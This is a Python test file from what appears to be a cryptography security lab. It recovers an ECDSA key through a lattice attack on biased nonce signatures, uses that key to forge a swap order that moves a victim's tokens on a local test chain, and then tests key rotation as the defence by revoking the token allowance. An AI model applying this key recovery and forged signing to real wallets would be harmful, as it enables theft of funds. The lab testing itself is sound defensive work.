"""Task 12 — Track E on-chain IMPACT + key-rotation re-test (Proposal §7.5/7.10).

Task 8 (test_recovered_key_signs_order.py) proved the crypto-level fact: a key recovered via
the HNP lattice attack produces signatures the Router's strict verifier accepts. That test is
explicitly "on_chain_execution=integration_incomplete" — it never touches a chain.

This file closes that gap: it submits the recovered-key-signed order to a REAL SwapRouter on a
real (local lab) anvil chain and asserts token balances actually move — the IMPACT evidence,
not just a verifier-would-accept claim. It then demonstrates the matching defence: rotating the
lab key revokes the old key's ERC20 allowance (the Router's only on-chain authorization
mechanism — it has no separate signer registry, see contracts/src/SwapRouter.sol `_validate`,
which checks only `ECDSA.recover(digest) == o.owner` plus `safeTransferFrom` for funds), so an
order signed with the OLD key is rejected even though the signature itself is still "valid".

Both tests are SLOW and need the live chain (`lab_chain` fixture in conftest.py); they SKIP with
a precise reason if no anvil/forge/cast toolchain is available to self-bootstrap one.
"""

import pytest
from eth_account import Account

from lab.common.chain_rpc import (
    erc20_allowance, erc20_approve, erc20_balance_of, faucet_drip, router_execute_swap, router_nonce, tx_ok,
)
from lab.common.curves import load_d1
from lab.common.eip712 import swap_order_digest
from lab.track_e.hnp import biased_signatures, recover_msb

# anvil's well-known PUBLIC dev keys (same ones scripts/chain/{reset,smoke}.sh use).
PK_DEPLOYER = "0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"
PK_RELAYER = "0x5de4111afa1a4b94908f83103eb1f1706367c2e68ca870fc3fb9a804cdab365a"
ONE_ETH = 10**18
AMOUNT_IN = 10**18  # 1 LBA (tokenA has 18 decimals)


def _domain(router_addr: str) -> dict:
    return {"name": "ECCLabSwapRouter", "version": "1", "chainId": "31337", "verifyingContract": router_addr}


def _sign_order(domain: dict, order: dict, private_key) -> str:
    digest = swap_order_digest(domain, order)
    return Account.unsafe_sign_hash(digest, private_key).signature.hex()


def _order(owner: str, token_a: str, token_b: str, recipient: str, nonce: int, deadline: int) -> dict:
    return {
        "owner": owner, "tokenIn": token_a, "tokenOut": token_b,
        "amountIn": str(AMOUNT_IN), "minAmountOut": "1",
        "recipient": recipient, "nonce": str(nonce), "deadline": str(deadline),
    }


def _fund_and_approve(rpc, manifest, account_address, private_key, funder_key=PK_RELAYER):
    rpc.set_balance(account_address, ONE_ETH)
    receipt = faucet_drip(rpc, manifest["faucet"], funder_key, account_address)
    assert tx_ok(receipt), f"faucet drip failed: {receipt}"
    receipt = erc20_approve(rpc, manifest["tokenA"]["address"], private_key, manifest["router"], 2**256 - 1)
    assert tx_ok(receipt), f"approve failed: {receipt}"


@pytest.mark.slow
def test_recovered_key_signs_order_balance_changes(lab_chain):
    """LIVE: the attacker's recovered key signs a SwapOrder as the victim, a relayer submits it to
    the real Router, and the victim's/attacker's on-chain token balances actually change."""
    rpc, manifest = lab_chain["rpc"], lab_chain["manifest"]
    router, token_a, token_b = manifest["router"], manifest["tokenA"]["address"], manifest["tokenB"]["address"]
    # Real Track E recovery, done IN this test (small/fast config shared with Task 8's test: 60 sigs,
    # 8 zero MSB bits). The recovered key is this test's own account; no state is shared across tests.
    c = load_d1()["secp256k1"]
    d, Q, sigs = biased_signatures(c, count=60, zero_msb_bits=8, seed=2026)
    found, _ = recover_msb(c, Q, sigs, zero_msb_bits=8)
    assert found == d  # independent check: the attack actually recovered the real key
    victim = Account.from_key(found.to_bytes(32, "big"))
    attacker = Account.create().address  # fresh recipient per run: any balance increase is unambiguous

    _fund_and_approve(rpc, manifest, victim.address, victim.key)

    victim_in_before = erc20_balance_of(rpc, token_a, victim.address)
    attacker_out_before = erc20_balance_of(rpc, token_b, attacker)
    assert attacker_out_before == 0  # a fresh address, so any increase below is unambiguous

    nonce = router_nonce(rpc, router, victim.address)
    deadline = rpc.block_timestamp() + 600
    order = _order(victim.address, token_a, token_b, attacker, nonce, deadline)
    sig = _sign_order(_domain(router), order, victim.key)

    receipt = router_execute_swap(rpc, router, PK_RELAYER, order, sig)
    assert tx_ok(receipt), f"executeSwap reverted: {receipt}"

    victim_in_after = erc20_balance_of(rpc, token_a, victim.address)
    attacker_out_after = erc20_balance_of(rpc, token_b, attacker)
    # Impact: the victim's tokenA balance dropped by exactly amountIn, and the attacker-chosen
    # recipient, previously empty, now holds the swapped-out tokenB — funds moved on-chain.
    assert victim_in_before - victim_in_after == AMOUNT_IN
    assert attacker_out_after > attacker_out_before


@pytest.mark.slow
def test_rotated_key_revokes_old_allowance(lab_chain):
    """LIVE: rotating the lab signer key revokes the OLD key's ERC20 allowance (the Router's only
    on-chain authorization — it has no separate signer registry). An order signed with the old
    key is then rejected on-chain even though the ECDSA signature itself still recovers correctly;
    the same order format signed with the NEW key succeeds."""
    rpc, manifest = lab_chain["rpc"], lab_chain["manifest"]
    router, token_a, token_b = manifest["router"], manifest["tokenA"]["address"], manifest["tokenB"]["address"]
    # Fresh, independently funded accounts: this test never depends on any other test's chain state.
    old_key_acct = Account.create()  # stand-in for the compromised key being rotated away from
    new_key_acct = Account.create()  # the freshly rotated-to key

    _fund_and_approve(rpc, manifest, old_key_acct.address, old_key_acct.key)
    _fund_and_approve(rpc, manifest, new_key_acct.address, new_key_acct.key)
    assert erc20_allowance(rpc, token_a, old_key_acct.address, router) > 0

    # Pre-rotation: the old key's order WORKS (proves the later rejection is caused by the revoke).
    pre_nonce = router_nonce(rpc, router, old_key_acct.address)
    pre_order = _order(old_key_acct.address, token_a, token_b, old_key_acct.address, pre_nonce,
                       rpc.block_timestamp() + 600)
    pre_sig = _sign_order(_domain(router), pre_order, old_key_acct.key)
    assert tx_ok(router_execute_swap(rpc, router, PK_RELAYER, pre_order, pre_sig))

    # --- Rotate: revoke the OLD key's allowance (lab/track_e/experiments/rotate_retest.py
    # automates exactly this step + the re-test below). ---
    revoke_receipt = erc20_approve(rpc, token_a, old_key_acct.key, router, 0)
    assert tx_ok(revoke_receipt), f"revoke failed: {revoke_receipt}"
    assert erc20_allowance(rpc, token_a, old_key_acct.address, router) == 0

    deadline = rpc.block_timestamp() + 600

    # OLD key: signature is still cryptographically valid, but the Router's transferFrom now
    # has no allowance to pull from -> the transaction is rejected on-chain.
    old_nonce = router_nonce(rpc, router, old_key_acct.address)
    old_order = _order(old_key_acct.address, token_a, token_b, old_key_acct.address, old_nonce, deadline)
    old_sig = _sign_order(_domain(router), old_order, old_key_acct.key)
    old_balance_before = erc20_balance_of(rpc, token_a, old_key_acct.address)
    old_receipt = router_execute_swap(rpc, router, PK_RELAYER, old_order, old_sig)
    assert not tx_ok(old_receipt), f"order signed with the REVOKED old key should be rejected: {old_receipt}"
    assert erc20_balance_of(rpc, token_a, old_key_acct.address) == old_balance_before  # no funds moved

    # NEW key: full allowance, order accepted and balances move.
    new_nonce = router_nonce(rpc, router, new_key_acct.address)
    new_order = _order(new_key_acct.address, token_a, token_b, new_key_acct.address, new_nonce, deadline)
    new_sig = _sign_order(_domain(router), new_order, new_key_acct.key)
    new_balance_before = erc20_balance_of(rpc, token_a, new_key_acct.address)
    new_receipt = router_execute_swap(rpc, router, PK_RELAYER, new_order, new_sig)
    assert tx_ok(new_receipt), f"order signed with the new key should succeed: {new_receipt}"
    assert new_balance_before - erc20_balance_of(rpc, token_a, new_key_acct.address) == AMOUNT_IN
